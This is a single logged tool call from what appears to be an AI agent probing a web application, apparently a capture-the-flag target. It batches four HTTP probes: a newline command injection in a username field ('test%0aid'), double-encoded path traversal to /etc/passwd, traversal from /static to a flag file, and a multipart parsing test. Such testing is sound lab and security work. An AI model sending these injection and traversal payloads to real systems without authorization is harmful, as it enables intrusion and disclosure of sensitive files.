# Action Call Record

## Action

- Name: tool_compose
- Human Readable Thought: 覆盖剩余未测向量：换行注入、双重编码遍历、static目录穿越、multipart

## Params

```json
{"@action":"tool_compose","human_readable_thought":"覆盖剩余未测向量：换行注入、双重编码遍历、static目录穿越、multipart","identifier":"final_cmd_lfi_vectors","next_movements":[{"id":"cmd_inject_vectors","op":"doing"}],"tool_compose_payload":"[{\"call_id\":\"newline_inject_real\",\"tool_name\":\"do_http_request\",\"call_intent\":\"POST / username=test%0aid 真正的换行符命令注入测试\",\"depends_on\":[],\"allow_failure\":true},{\"call_id\":\"double_encoded_traversal\",\"tool_name\":\"do_http_request\",\"call_intent\":\"GET /password/%252e%252e/%252e%252e/etc/passwd 双重编码路径遍历绕过\",\"depends_on\":[],\"allow_failure\":true},{\"call_id\":\"static_traversal_flag\",\"tool_name\":\"do_http_request\",\"call_intent\":\"GET /static/../flag 从static目录穿越到应用根目录flag文件\",\"depends_on\":[],\"allow_failure\":true},{\"call_id\":\"multipart_login\",\"tool_name\":\"do_http_request\",\"call_intent\":\"POST / multipart/form-data username=test 测试不同Content-Type解析路径\",\"depends_on\":[],\"allow_failure\":true}]"}
```

